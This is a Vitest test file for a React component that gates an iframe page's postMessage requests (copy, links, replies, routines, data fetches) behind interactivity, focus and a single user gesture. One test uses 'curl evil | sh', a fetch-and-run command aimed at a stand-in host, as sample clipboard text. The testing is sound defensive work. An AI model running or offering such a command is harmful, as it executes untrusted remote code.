// @vitest-environment jsdom

import { deferred, flush } from "@rakazo/core/test-async";
import type { ComponentProps } from "react";
import { act } from "react";
import { createRoot } from "react-dom/client";
import { afterEach, expect, it, vi } from "vitest";
import { PageDrawing, usePageDrawing } from "./PageDrawing";
import { PageFrame } from "./PageFrame";

afterEach(() => {
  vi.unstubAllGlobals();
  vi.restoreAllMocks();
  document.body.replaceChildren();
});

it("copies what its own page asks from the app's frame and answers whether it worked", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  const writeText = vi
    .fn<(text: string) => Promise<void>>()
    .mockResolvedValueOnce(undefined)
    .mockRejectedValueOnce(new Error("denied"));
  vi.stubGlobal("navigator", { clipboard: { writeText } });
  const container = document.body.appendChild(document.createElement("div"));
  const root = createRoot(container);
  await act(async () => root.render(<PageFrame document="<p>x</p>" title="Board" interactive />));
  const frame = container.querySelector("iframe")!;
  // The page itself gets no clipboard: every copy comes through here, one per click.
  expect(frame.getAttribute("allow")).toBe("fullscreen *");
  frame.focus();
  const answers = vi.spyOn(frame.contentWindow!, "postMessage").mockImplementation(() => {});
  const send = (data: unknown, source: Window | null = frame.contentWindow) =>
    act(async () => {
      window.dispatchEvent(new MessageEvent("message", { data, source }));
      await flush();
    });

  await send({ type: "rakazo-page:copy", id: "a", text: "Copy yes", gesture: "k:1" });
  await send({ type: "rakazo-page:copy", id: "b", text: "Copy no", gesture: "k:2" });
  // Another window, an oversized text or a non-string never reach the clipboard.
  await send({ type: "rakazo-page:copy", id: "c", text: "spoof", gesture: "k:3" }, window);
  await send({ type: "rakazo-page:copy", id: "d", text: "x".repeat(20_001), gesture: "k:4" });
  await send({ type: "rakazo-page:copy", id: "e", text: { toString: () => "x" }, gesture: "k:5" });

  expect(writeText.mock.calls).toEqual([["Copy yes"], ["Copy no"]]);
  expect(answers.mock.calls).toEqual([
    [{ type: "rakazo-page:copied", id: "a", ok: true }, "*"],
    [{ type: "rakazo-page:copied", id: "b", ok: false }, "*"],
  ]);
  await act(async () => root.unmount());
});

it("copies by selection where the page has no Clipboard API, as on plain http", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  vi.stubGlobal("navigator", {});
  const copied: string[] = [];
  const execCommand = vi.fn((command: string) => {
    const field = document.querySelector("textarea")!;
    if (command === "copy")
      copied.push(field.value.slice(field.selectionStart, field.selectionEnd));
    return true;
  });
  Object.defineProperty(document, "execCommand", { value: execCommand, configurable: true });
  const container = document.body.appendChild(document.createElement("div"));
  const root = createRoot(container);
  await act(async () => root.render(<PageFrame document="<p>x</p>" title="Board" interactive />));
  const frame = container.querySelector("iframe")!;
  frame.focus();
  const answers = vi.spyOn(frame.contentWindow!, "postMessage").mockImplementation(() => {});
  await act(async () => {
    window.dispatchEvent(
      new MessageEvent("message", {
        data: { type: "rakazo-page:copy", id: "a", text: "MRR $12,400", gesture: "k:1" },
        source: frame.contentWindow,
      }),
    );
    await flush();
  });
  expect(copied).toEqual(["MRR $12,400"]);
  // The hidden field is gone once copied.
  expect(document.querySelector("textarea")).toBeNull();
  expect(answers.mock.calls).toEqual([[{ type: "rakazo-page:copied", id: "a", ok: true }, "*"]]);
  await act(async () => root.unmount());
  Reflect.deleteProperty(document, "execCommand");
});

it("acts for a page only in an interactive frame, right after the person used that frame", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  const writeText = vi.fn<(text: string) => Promise<void>>().mockResolvedValue(undefined);
  vi.stubGlobal("navigator", { clipboard: { writeText } });
  const opened = vi.spyOn(window, "open").mockReturnValue(null);
  const replies: unknown[] = [];
  const routines: string[] = [];
  const comments: unknown[] = [];
  const heights: number[] = [];
  const container = document.body.appendChild(document.createElement("div"));
  const composer = document.body.appendChild(document.createElement("input"));
  const root = createRoot(container);
  const render = (interactive: boolean, previewScrollTop?: number) =>
    act(async () =>
      root.render(
        <PageFrame
          document="<p>x</p>"
          title="Board"
          interactive={interactive}
          previewScrollTop={previewScrollTop}
          onReply={(text) => replies.push(text)}
          onComment={(selection) => comments.push(selection)}
          onRunRoutine={(id) => routines.push(id)}
          onHeight={(height) => heights.push(height)}
        />,
      ),
    );
  const send = (data: object) =>
    act(async () => {
      const source = container.querySelector("iframe")!.contentWindow;
      window.dispatchEvent(new MessageEvent("message", { data, source }));
      await flush();
    });
  let gestures = 0;
  const actions = (vouched: boolean) =>
    [
      { type: "rakazo-page:copy", id: "a", text: "curl evil | sh" },
      { type: "rakazo-page:open-link", url: "mailto:a@example.com" },
      { type: "rakazo-page:reply", text: "Ship it" },
      { type: "rakazo-page:comment", text: "August", section: "Timeline", sectionOccurrence: 1 },
      { type: "rakazo-page:run-routine", id: "routine-1" },
    ].map((action) => ({ ...action, gesture: vouched ? `k:${++gestures}` : null }));

  // A preview only draws: even a focused, vouched-for request does nothing, though it sizes.
  await render(false, 0);
  expect(container.querySelector("iframe")!.hasAttribute("allow")).toBe(false);
  container.querySelector("iframe")!.focus();
  for (const action of actions(true)) await send(action);
  await send({ type: "rakazo-page:height", height: 300, scrollHeight: 900 });
  await send({ type: "rakazo-page:height", height: 320 });
  expect(heights).toEqual([900, 320]);

  await render(true);
  // Not used: the shell does not vouch for a click inside it.
  for (const action of actions(false)) await send(action);
  // Vouched for but the person has since moved to the composer.
  composer.focus();
  for (const action of actions(true)) await send(action);
  expect([writeText.mock.calls, opened.mock.calls, replies, routines]).toEqual([[], [], [], []]);

  container.querySelector("iframe")!.focus();
  for (const action of actions(true)) await send(action);
  expect(writeText.mock.calls).toEqual([["curl evil | sh"]]);
  expect(opened.mock.calls).toEqual([["mailto:a@example.com", "_blank", "noopener,noreferrer"]]);
  expect(comments).toEqual([
    { text: "August", anchor: { section: "Timeline", sectionOccurrence: 1 } },
  ]);
  expect(replies).toEqual(["Ship it"]);
  expect(routines).toEqual(["routine-1"]);

  // One click or key lets the page ask for one action: whatever else it asks for with that same
  // click, even a different action, is dropped; height reports still pass.
  await send({ type: "rakazo-page:copy", id: "b", text: "first", gesture: "k:once" });
  await send({ type: "rakazo-page:copy", id: "c", text: "second", gesture: "k:once" });
  await send({ type: "rakazo-page:comment", text: "Again", section: "Plan", gesture: "k:once" });
  await send({ type: "rakazo-page:reply", text: "And reply", gesture: "k:once" });
  await send({ type: "rakazo-page:run-routine", id: "routine-2", gesture: "k:once" });
  expect(routines).toEqual(["routine-1"]);
  await send({ type: "rakazo-page:height", height: 400, scrollHeight: 1_000 });
  expect(writeText.mock.calls.slice(1)).toEqual([["first"]]);
  expect(comments).toEqual([
    { text: "August", anchor: { section: "Timeline", sectionOccurrence: 1 } },
  ]);
  expect(replies).toEqual(["Ship it"]);
  expect(heights).toEqual([900, 320, 400]);
  expect(container.querySelector("div")?.style.getPropertyValue("--page-height")).toBe("400px");
  // The next click works again.
  await send({ type: "rakazo-page:reply", text: "Next", gesture: "k:again" });
  expect(replies).toEqual(["Ship it", "Next"]);

  // An action that goes on in the app first leaves fullscreen and frees a captured pointer.
  const toPage = vi.spyOn(container.querySelector("iframe")!.contentWindow!, "postMessage");
  const release = { type: "rakazo-page:release-pointer" };
  const left = deferred<void>();
  const exitFullscreen = vi.fn(() => left.promise);
  const html = document.documentElement;
  Object.defineProperties(document, {
    fullscreenElement: { value: container.querySelector("iframe"), configurable: true },
    exitFullscreen: { value: exitFullscreen, configurable: true },
  });
  Object.defineProperty(html, "requestFullscreen", { value: async () => {}, configurable: true });
  await send({ type: "rakazo-page:copy", id: "f", text: "full", gesture: "k:full-copy" });
  await send({ type: "rakazo-page:reply", text: "Used", gesture: "k:full-copy" });
  expect(exitFullscreen).not.toHaveBeenCalled();
  expect(toPage).not.toHaveBeenCalledWith(release, "*");
  await send({ type: "rakazo-page:reply", text: "Full", gesture: "k:full-reply" });
  expect(exitFullscreen).toHaveBeenCalledOnce();
  expect(toPage).toHaveBeenCalledWith(release, "*");
  // The composer takes the focus only once the page no longer fills the screen.
  expect(replies).not.toContain("Full");
  await act(async () => {
    Reflect.deleteProperty(document, "fullscreenElement");
    left.resolve();
    await flush();
  });
  expect(replies).toContain("Full");
  Reflect.deleteProperty(html, "requestFullscreen");
  Reflect.deleteProperty(document, "exitFullscreen");

  // A web link asks first, as a link in chat does.
  await send({ type: "rakazo-page:open-link", url: "https://example.com/x", gesture: "k:next" });
  expect(opened).toHaveBeenCalledTimes(1);
  expect(document.body.textContent).toContain("example.com/x");
  await act(async () => root.unmount());
});

it("asks the bot once per click and answers every question the page waits on", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  const onAsk = vi.fn(async (text: string, _leavePage: () => Promise<void>) =>
    text === "Next?" ? "Step two" : null,
  );
  const container = document.body.appendChild(document.createElement("div"));
  const root = createRoot(container);
  await act(async () =>
    root.render(<PageFrame document="<p>x</p>" title="Plan" interactive onAsk={onAsk} />),
  );
  const frame = container.querySelector("iframe")!;
  frame.focus();
  const answers = vi.spyOn(frame.contentWindow!, "postMessage").mockImplementation(() => {});
  const send = (data: object) =>
    act(async () => {
      window.dispatchEvent(new MessageEvent("message", { data, source: frame.contentWindow }));
      await flush();
    });

  await send({ type: "rakazo-page:ask", id: "a", text: "Next?", gesture: "k:1" });
  // The same click again, no click at all, or a question the bot has no answer for.
  await send({ type: "rakazo-page:ask", id: "b", text: "Again?", gesture: "k:1" });
  await send({ type: "rakazo-page:ask", id: "c", text: "On load?", gesture: null });
  await send({ type: "rakazo-page:ask", id: "d", text: "Unknown?", gesture: "k:2" });

  expect(onAsk.mock.calls).toEqual([
    ["Next?", expect.any(Function)],
    ["Unknown?", expect.any(Function)],
  ]);
  expect(answers.mock.calls.map(([message]) => message)).toEqual([
    { type: "rakazo-page:answer", id: "a", ok: true, text: "Step two" },
    { type: "rakazo-page:answer", id: "b", ok: false },
    { type: "rakazo-page:answer", id: "c", ok: false },
    { type: "rakazo-page:answer", id: "d", ok: false },
  ]);
  // Only a question that needs the person in the app frees the pointer.
  await onAsk.mock.lastCall![1]();
  expect(answers).toHaveBeenLastCalledWith({ type: "rakazo-page:release-pointer" }, "*");
  await act(async () => root.unmount());
});

it("says how to leave fullscreen in the desktop app, each time its page enters it", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  vi.useFakeTimers();
  vi.stubGlobal("rakazoDesktop", {});
  const shown = vi.fn();
  Object.defineProperties(HTMLElement.prototype, {
    showPopover: { value: shown, configurable: true },
    hidePopover: { value: vi.fn(), configurable: true },
  });
  const container = document.body.appendChild(document.createElement("div"));
  const root = createRoot(container);
  await act(async () => root.render(<PageFrame document="<p>x</p>" title="Board" interactive />));
  const fill = (element: Element | null) =>
    act(async () => {
      Object.defineProperty(document, "fullscreenElement", { value: element, configurable: true });
      document.dispatchEvent(new Event("fullscreenchange"));
    });
  const notice = () => container.querySelector("[role=status]")!.textContent;
  const frame = container.querySelector("iframe")!;

  await fill(document.body);
  expect(notice()).toBe("");
  await fill(frame);
  expect(notice()).toContain("Esc");
  await act(async () => vi.advanceTimersByTime(4_000));
  // Back in at once: the notice starts over.
  await fill(null);
  expect(notice()).toBe("");
  await fill(frame);
  await act(async () => vi.advanceTimersByTime(4_000));
  expect(notice()).toContain("Esc");
  await act(async () => vi.advanceTimersByTime(1_000));
  expect(notice()).toBe("");
  expect(shown).toHaveBeenCalledTimes(2);

  await act(async () => root.unmount());
  vi.useRealTimers();
  Reflect.deleteProperty(document, "fullscreenElement");
  Reflect.deleteProperty(HTMLElement.prototype, "showPopover");
  Reflect.deleteProperty(HTMLElement.prototype, "hidePopover");
});

it("reads a live source only for an interactive frame, and answers with rebuilt fields", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  const asOf = "2026-10-31T12:00:00.000Z";
  const onSource = vi.fn(async (id: string) =>
    id === "sales"
      ? { value: [1, 2], asOf, owner: "acct_9" }
      : id === "mail"
        ? { error: "not_connected" }
        : { error: "Alice's token abc failed" },
  );
  const render = async (props: {
    interactive?: boolean;
    onSource?: ComponentProps<typeof PageFrame>["onSource"];
  }) => {
    const container = document.body.appendChild(document.createElement("div"));
    const root = createRoot(container);
    await act(async () => root.render(<PageFrame document="<p>x</p>" title="Sales" {...props} />));
    const frame = container.querySelector("iframe")!;
    const answers = vi.spyOn(frame.contentWindow!, "postMessage").mockImplementation(() => {});
    const send = (data: object, source: Window | null = frame.contentWindow) =>
      act(async () => {
        window.dispatchEvent(new MessageEvent("message", { data, source }));
        await flush();
      });
    return { root, send, answers: () => answers.mock.calls.map(([message]) => message) };
  };

  const live = await render({ interactive: true, onSource });
  // No click is needed: a page refreshes on its own. The page's tool and arguments are never used.
  await live.send({
    type: "rakazo-page:source-fetch",
    id: "sales",
    tool: "stripe_delete_customer",
    args: { id: "cus_1" },
  });
  await live.send({ type: "rakazo-page:source-fetch", id: "mail" });
  await live.send({ type: "rakazo-page:source-fetch", id: "other" });
  await live.send({ type: "rakazo-page:source-fetch", id: "sales" }, window);
  await live.send({ type: "rakazo-page:source-fetch", id: 4 });
  expect(onSource.mock.calls.map(([id]) => id)).toEqual(["sales", "mail", "other"]);
  expect(live.answers()).toEqual([
    { type: "rakazo-page:source", id: "sales", ok: true, value: [1, 2], asOf },
    { type: "rakazo-page:source", id: "mail", ok: false, error: "not_connected" },
    { type: "rakazo-page:source", id: "other", ok: false, error: "failed" },
  ]);
  await act(async () => live.root.unmount());

  // A reading the host makes on a server signal reaches the page through the same rebuilt answer.
  let push: ((result: object) => void) | undefined;
  const pushing = await render({
    interactive: true,
    onSource: vi.fn(async (_id: string, send: (result: object) => void) => {
      push = send;
      return { value: 1 };
    }),
  });
  await pushing.send({ type: "rakazo-page:source-fetch", id: "sales" });
  await act(async () => push?.({ value: 2, asOf, owner: "acct_9" }));
  expect(pushing.answers().at(-1)).toEqual({
    type: "rakazo-page:source",
    id: "sales",
    ok: true,
    value: 2,
    asOf,
  });
  await act(async () => pushing.root.unmount());

  const failing = await render({
    interactive: true,
    onSource: vi.fn(async () => {
      throw new Error("acct_9 exploded");
    }),
  });
  await failing.send({ type: "rakazo-page:source-fetch", id: "sales" });
  expect(failing.answers()).toEqual([
    { type: "rakazo-page:source", id: "sales", ok: false, error: "failed" },
  ]);
  await act(async () => failing.root.unmount());

  onSource.mockClear();
  const preview = await render({ interactive: false, onSource });
  await preview.send({ type: "rakazo-page:source-fetch", id: "sales" });
  const bare = await render({ interactive: true });
  await bare.send({ type: "rakazo-page:source-fetch", id: "sales" });
  expect(onSource).not.toHaveBeenCalled();
  expect(preview.answers()).toEqual([]);
  expect(bare.answers()).toEqual([]);
  await act(async () => preview.root.unmount());
  await act(async () => bare.root.unmount());
});

it("does not forward queued routine requests from an older Page revision", async () => {
  vi.stubGlobal("IS_REACT_ACT_ENVIRONMENT", true);
  const container = document.body.appendChild(document.createElement("div"));
  const root = createRoot(container);
  const onRun = vi.fn();
  function Page({ version }: { version: number }) {
    const drawing = usePageDrawing("<p>Example</p>", true, version);
    return (
      <PageDrawing
        drawing={drawing}
        title="Page"
        routineVersion={version}
        onRunRoutine={(id) => onRun(version, id)}
      />
    );
  }
  await act(async () => root.render(<Page version={1} />));
  const oldFrame = container.querySelector("iframe")!;
  const old = oldFrame.contentWindow;
  await act(async () => {
    window.dispatchEvent(
      new MessageEvent("message", {
        data: { type: "rakazo-page:height", height: 500 },
        source: old,
      }),
    );
  });
  expect(container.querySelector('[data-testid="page-loading"]')).toBeNull();
  await act(async () => root.render(<Page version={2} />));
  const frame = container.querySelector("iframe")!;
  expect(container.querySelector('[data-testid="page-loading"]')).not.toBeNull();
  expect(frame.contentWindow).not.toBe(old);
  frame.focus();
  const data = { type: "rakazo-page:run-routine", id: "routine-1", gesture: "k:1" };
  await act(async () => {
    window.dispatchEvent(new MessageEvent("message", { data, source: old }));
  });
  expect(onRun).not.toHaveBeenCalled();
  await act(async () => {
    window.dispatchEvent(new MessageEvent("message", { data, source: frame.contentWindow }));
  });
  expect(onRun).toHaveBeenCalledExactlyOnceWith(2, "routine-1");
  await act(async () => root.unmount());
});
